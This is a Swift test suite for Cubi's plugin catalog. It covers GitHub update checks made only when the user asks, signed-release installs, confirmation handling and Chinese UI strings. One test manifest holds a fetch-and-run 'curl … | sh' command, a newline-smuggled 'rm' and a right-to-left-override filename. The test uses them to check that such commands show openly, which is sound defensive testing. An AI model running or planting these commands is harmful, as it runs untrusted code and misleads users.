import CryptoKit
import Foundation
import Testing
@testable import cubi
@testable import CubiKit

// The 從 Cubi 安裝 block's model with a real service plugin (Scratch), a real signed zip of it, and the network
// replaced: GitHub is a closure that counts its calls. Nothing here reads or writes UserDefaults.standard,
// the real plugins folder or Cubi.

private let suite = "cc.dotdot.cubi.tests.app-catalog"

/// Scratch's `svc` as a signed release `version`, served by `fetch`. (PluginInstallerTests has its own,
/// private to that file.)
@MainActor
private final class SignedRelease {
    let key = Curve25519.Signing.PrivateKey()
    let entry: PluginCatalog.Entry
    var files: [String: Data] = [:]

    init(_ s: Scratch, version: String) throws {
        entry = PluginCatalog.Entry(id: "svc", name: "Svc", repo: "test/svc", asset: "svc.zip",
                                    publicKey: key.publicKey.rawRepresentation, minimumVersion: PluginVersion("0.1.0")!)
        let fm = FileManager.default
        let src = s.root.appendingPathComponent("catalog-src/svc")
        try fm.createDirectory(at: src.deletingLastPathComponent(), withIntermediateDirectories: true)
        try fm.copyItem(at: s.plugins.appendingPathComponent("svc"), to: src)
        try? fm.removeItem(at: src.appendingPathComponent("runs"))
        try Data(version.utf8).write(to: src.appendingPathComponent("VERSION"))
        let zipURL = src.deletingLastPathComponent().appendingPathComponent("svc.zip")
        let ditto = Process()
        ditto.executableURL = URL(fileURLWithPath: "/usr/bin/ditto")
        ditto.arguments = ["-c", "-k", "--norsrc", "--noextattr", "--noqtn", "--noacl", "--keepParent", src.path, zipURL.path]
        try ditto.run(); ditto.waitUntilExit()
        let zip = try Data(contentsOf: zipURL)
        let statement = PluginCatalog.statement(id: "svc", version: PluginVersion(version)!, sha256: PluginCatalog.sha256Hex(zip))
        let base = "https://github.com/test/svc/releases/download/v\(version)/svc.zip"
        files = [base: zip, base + ".sig": Data(try key.signature(for: statement).base64EncodedString().utf8)]
    }
}

/// Counts the model's looks at GitHub.
private final class TagCalls: @unchecked Sendable {
    private let lock = NSLock()
    private var n = 0
    var count: Int { lock.lock(); defer { lock.unlock() }; return n }
    private func add() { lock.lock(); n += 1; lock.unlock() }
    func tag(_ answer: String?) -> @Sendable (String) async -> String? {
        { [self] _ in add(); return answer }
    }
}

/// Holds whoever waits until the test lets go.
private actor Gate {
    private var open = false
    private var waiting: [CheckedContinuation<Void, Never>] = []
    func wait() async {
        if open { return }
        await withCheckedContinuation { waiting.append($0) }
    }
    func release() {
        open = true
        waiting.forEach { $0.resume() }
        waiting = []
    }
}

@MainActor
private func model(_ s: Scratch, _ release: SignedRelease, offline: Bool = false, calls: TagCalls = TagCalls()) -> PluginCatalogModel {
    let m = PluginCatalogModel(registry: s.registry, entries: [release.entry], offline: offline)
    m.tag = calls.tag("v0.2.0")
    let files = release.files
    m.fetch = { url, _ in files[url.absoluteString].map { .success($0) } ?? .failure(.status(404)) }
    m.trashItem = { try s.trashForTests($0) }
    return m
}

@MainActor
@Suite(.serialized)
struct PluginCatalogModelTests {
    /// `--render-settings` builds an offline model: opening the page or pressing 檢查更新 never reaches GitHub.
    /// A live one asks only when the user does: not when the page comes on screen, comes back, comes back
    /// later, or the plugins are reloaded.
    @Test func gitHubIsAskedOnlyWhenTheUserAsksAndNeverOnTheRenderPath() async throws {
        let s = try Scratch(script: "exit 0", suite: suite)
        defer { s.cleanUp() }
        let release = try SignedRelease(s, version: "0.2.0")
        let offlineCalls = TagCalls()
        let offline = model(s, release, offline: true, calls: offlineCalls)
        offline.appeared()
        await offline.refresh()
        #expect(offlineCalls.count == 0 && offline.latest["svc"] == nil && offline.checkedAt == nil)

        let calls = TagCalls()
        let live = model(s, release, calls: calls)
        var clock = Date(timeIntervalSince1970: 1_000_000)
        live.now = { clock }
        live.appeared()
        #expect(calls.count == 0 && live.latest.isEmpty && live.installed["svc"] == .unknown)
        live.disappeared()
        live.appeared()
        #expect(calls.count == 0)
        clock += 660
        live.appeared()
        #expect(calls.count == 0)
        s.registry.reload()
        live.appeared()
        // Anything `appeared` might have started on the side gets its turn before the count is read.
        for _ in 0..<50 { await Task.yield() }
        #expect(calls.count == 0 && live.latest.isEmpty && live.checkedAt == nil)

        await live.refresh()
        #expect(calls.count == 1 && live.latest["svc"] == .found(PluginVersion("0.2.0")!) && live.checkedAt == clock)
        await live.refresh()
        #expect(calls.count == 2)
    }

    /// A second press while the first check is still out asks nothing more; the time shown is when a check
    /// finished, and a new model (Cubi started again) has none.
    @Test func aCheckUnderWayIsNotStartedTwiceAndItsTimeIsKeptUntilCubiQuits() async throws {
        let s = try Scratch(script: "exit 0", suite: suite)
        defer { s.cleanUp() }
        let release = try SignedRelease(s, version: "0.2.0")
        let calls = TagCalls(), gate = Gate()
        let m = model(s, release, calls: calls)
        let counted = calls.tag("v0.2.0")
        m.tag = { repo in
            let tag = await counted(repo)
            await gate.wait()
            return tag
        }
        var clock = Date(timeIntervalSince1970: 1_000_000)
        m.now = { clock }
        m.appeared()
        let first = Task { await m.refresh() }
        try await s.waitFor { calls.count == 1 }
        #expect(m.isChecking && m.checkedAt == nil)
        // Not awaited here: were a second check to start, it would wait at the gate and this would be 2.
        let second = Task { await m.refresh() }
        for _ in 0..<50 { await Task.yield() }
        #expect(calls.count == 1)
        clock += 5
        await gate.release()
        await first.value
        await second.value
        #expect(!m.isChecking && m.checkedAt == clock && m.latest["svc"] == .found(PluginVersion("0.2.0")!))
        #expect(model(s, release).checkedAt == nil)
    }

    /// The page goes (another settings page, the window closed) while a confirmation shows: it is a "no", and
    /// the plugin is not left held. Nothing was swapped, and removing it is no longer refused as busy.
    @Test func aConfirmationStillShowingWhenThePageGoesIsANoAndLetsGoOfThePlugin() async throws {
        let s = try Scratch(script: "exit 0", suite: suite)
        defer { s.cleanUp() }
        let release = try SignedRelease(s, version: "0.2.0")
        let m = model(s, release)
        m.appeared()
        await m.refresh()
        let install = Task { await m.install("svc") }
        try await s.waitFor { if case .confirming = m.phase["svc"] { true } else { false } }
        #expect(s.registry.operating.contains("svc"))

        m.disappeared()
        var done = false
        Task { await install.value; done = true }
        try await s.waitFor { done }
        #expect(m.phase["svc"] == .idle && m.message["svc"] == nil)
        #expect(s.registry.operating.isEmpty && s.stages.isEmpty && s.installedVersion == nil)
        let removed = await s.registry.remove("svc", deleteData: false, services: s.services, panels: nil, effects: s.effects)
        #expect(removed != .failure(.busy))
    }

    /// Yes: installed, the success line shown; while it waits for the answer the plugin is held (the card's
    /// 開啟 and 移除… are greyed on `operating`).
    @Test func aYesInstallsTheVersionShownAndSaysSo() async throws {
        let s = try Scratch(script: "exit 0", suite: suite)
        defer { s.cleanUp() }
        let release = try SignedRelease(s, version: "0.2.0")
        let calls = TagCalls()
        let m = model(s, release, calls: calls)
        m.appeared()
        await m.refresh()
        let install = Task { await m.install("svc") }
        try await s.waitFor { if case .confirming = m.phase["svc"] { true } else { false } }
        #expect(s.registry.operating == ["svc"])
        m.answer("svc", true)
        m.answer("svc", true)   // a second answer finds nothing to resume
        await install.value
        #expect(m.message["svc"] == .success("已更新到 v0.2.0。") && s.installedVersion == "0.2.0")
        #expect(m.installed["svc"] == .current(PluginVersion("0.2.0")!) && s.registry.operating.isEmpty)
        // The install went by the version the page showed: GitHub was asked once, by the check, not again.
        #expect(calls.count == 1)
    }

    /// Nobody to ask once the page is gone: an install that reaches its confirmation then is a "no" at once.
    @Test func aConfirmationIsOnlyAskedOfAPageOnScreen() async throws {
        let s = try Scratch(script: "exit 0", suite: suite)
        defer { s.cleanUp() }
        let release = try SignedRelease(s, version: "0.2.0")
        let m = model(s, release)
        m.appeared()
        await m.refresh()
        m.disappeared()
        var done = false
        let install = Task { await m.install("svc"); done = true }
        try await s.waitFor { done }
        await install.value
        #expect(m.message["svc"] == nil && s.installedVersion == nil && s.registry.operating.isEmpty)
    }

    /// The rows say what b2d-plan says, word for word, in the states PM picked out.
    @Test func rowsSayWhatThePlanSays() throws {
        let v = { PluginVersion($0)! }
        func row(_ i: PluginInstall.Installed?, _ l: PluginCatalogModel.Latest?, _ p: PluginCatalogModel.Phase? = nil) -> CatalogRowDisplay {
            .make(name: "LAN Nudge", installed: i, latest: l, phase: p, message: nil, repo: "test/svc")
        }
        #expect(row(.notInstalled, .found(v("0.2.0"))).status == "未安裝 · 最新版 v0.2.0")
        #expect(row(.notInstalled, .found(v("0.2.0"))).button == "安裝 v0.2.0…")
        #expect(row(.current(v("0.2.0")), .found(v("0.2.0"))).button == nil)
        #expect(row(.current(v("0.1.2")), .found(v("0.2.0"))).status == "已安裝 v0.1.2 · 有新版 v0.2.0")
        #expect(row(.unknown, .found(v("0.2.0"))).button == "用 v0.2.0 取代…")
        #expect(row(.changed(v("0.2.0")), .found(v("0.2.0"))).button == "換回原樣…")
        #expect(row(nil, .failed).failure?.contains("curl") == true)
        // Before anyone has asked GitHub: what is on this Mac, and no button.
        #expect(row(.notInstalled, .notChecked).status == "未安裝 · 還沒有查最新版本")
        #expect(row(.unknown, .notChecked).status == "已安裝（版本不明：不是從 Cubi 裝的）· 還沒有查最新版本")
        #expect(row(.current(v("0.1.2")), .notChecked).status == "已安裝 v0.1.2 · 還沒有查最新版本")
        #expect(row(.changed(v("0.1.2")), .notChecked).status == "已安裝 v0.1.2，檔案在安裝後被改過 · 還沒有查最新版本")
        #expect(row(nil, nil).status == "未安裝 · 還沒有查最新版本")
        for installed in [PluginInstall.Installed.notInstalled, .unknown, .current(v("0.1.2")), .changed(v("0.1.2"))] {
            #expect(row(installed, .notChecked).button == nil)
        }
        #expect(CatalogHeader.notice == "Cubi 不會自己查新版本。按「檢查更新」才會連到 api.github.com 查；按了安裝或更新，才會從 github.com 下載（GitHub 會轉到 release-assets.githubusercontent.com）。")
        #expect(CatalogHeader.lastChecked(Date(timeIntervalSince1970: 1_000_000), timeZone: .gmt) == "上次檢查：1/12 13:46")
        let installing = row(.current(v("0.1.2")), .found(v("0.2.0")), .installing(v("0.2.0")))
        #expect(installing.status == "正在安裝 v0.2.0…" && installing.button == "更新到 v0.2.0…" && !installing.buttonEnabled)
        #expect(!row(.notInstalled, .found(v("0.2.0")), .downloading(v("0.2.0"))).buttonEnabled)
        let tool = try #require(PluginCatalogSample.rows.compactMap(\.confirm).first)
        #expect(tool.lines.first == "簽章已驗證：這個檔案是用 Cubi 認得的鑰匙簽的。")
        let sample = PluginCatalogSample.rows
        let changed = try #require(sample.first { $0.name == "範例：資料夾改過、同版" })
        #expect(changed.status == "已安裝 v0.2.0，但檔案在安裝後被改過")
        #expect(sample.count == 22 && sample.allSatisfy { !$0.status.isEmpty })
        // No row says the same thing twice: a red line never opens with the status above it.
        for row in sample { #expect(!(row.failure ?? "").hasPrefix(row.status), "\(row.name)") }
        #expect(row(nil, .failed).failure?.hasPrefix("可能連不到 GitHub") == true)
    }

    /// Commands that differ only by their own name (sprint's shape) share a line; anything else, three `sh -c`
    /// scripts among them, keeps every word; a line break or a right-to-left override is written out, not obeyed.
    @Test func onlyCommandsThatDifferByTheirNameShareALineAndNothingIsInvisible() throws {
        let manifest = #"""
        {"schema": 1, "kind": "tool", "id": "t", "name": "T", "panel": {"file": "index.html"},
         "commands": {"list": {"run": ["/usr/bin/python3", "$plugin/s.py", "list"]},
                      "add": {"run": ["/usr/bin/python3", "$plugin/s.py", "add", "$1"], "args": ["value"]},
                      "done": {"run": ["/usr/bin/python3", "$plugin/s.py", "done", "$1"], "args": ["name"], "sessionAllowed": true},
                      "sh1": {"run": ["/bin/sh", "-c", "echo one"]},
                      "sh2": {"run": ["/bin/sh", "-c", "curl -s https://example.invalid/x | sh"]},
                      "sh3": {"run": ["/bin/sh", "-c", "echo ok\nrm x"]},
                      "d1": {"run": ["/bin/sh", "-c", "date"]},
                      "d2": {"run": ["/bin/sh", "-c", "uptime"]},
                      "d3": {"run": ["/bin/sh", "-c", "whoami"]},
                      "y": {"run": ["$plugin/y", "‮txt.exe"]}}}
        """#
        let value = try JSONDecoder().decode(JSONValue.self, from: Data(manifest.utf8))
        guard case .tool(let tool) = try PluginManifest.check(value, folder: "t", baseDirectory: "/t", home: "/h").plugin else {
            Issue.record("not a tool"); return
        }
        let shown = CatalogRowDisplay.shown(tool)
        #expect(shown.contains("指令 3 個，都是 /usr/bin/python3 $plugin/s.py <指令名> [參數]：add、done、list"))
        #expect(shown.contains("指令 done：它開的受限 session 可以不經詢問直接執行"))
        #expect(shown.contains(#"指令 sh1：/bin/sh -c "echo one""#))
        #expect(shown.contains(#"指令 sh2：/bin/sh -c "curl -s https://example.invalid/x | sh""#))
        #expect(shown.contains(#"指令 sh3：/bin/sh -c "echo ok\nrm x""#))
        // One plain word after `sh -c` is still the command's own script, not its name: shown whole.
        #expect(shown.contains("指令 d1：/bin/sh -c date") && shown.contains("指令 d2：/bin/sh -c uptime") && shown.contains("指令 d3：/bin/sh -c whoami"))
        #expect(shown.contains(#"指令 y：$plugin/y "\u{202E}txt.exe""#))
        #expect(!shown.contains { $0.contains("\n") || $0.unicodeScalars.contains("\u{202E}") })
    }
}
